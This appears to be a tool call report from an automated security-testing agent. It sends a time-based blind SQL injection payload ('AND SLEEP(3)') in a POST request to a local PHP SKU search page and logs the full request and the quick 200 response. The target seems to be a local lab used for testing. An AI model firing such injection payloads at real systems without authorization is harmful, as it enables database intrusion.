# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Call ID**: 3EP0EDGg4P3hPAkUNg45YwfAzGA

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: search=test' AND SLEEP(3)-- -
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (288 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 35
Content-Type: application/x-www-form-urlencoded

search=test%27+AND+SLEEP%283%29--+-
[info] remote 127.0.0.1:8081 is open
[info] dns: 305ns, connect: 200.381µs, server: 28.405647ms, total: 29.032917ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:288] saved to /home/djx/yakit-projects/temp/http-request-898973890.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-914357922.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 14:26:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
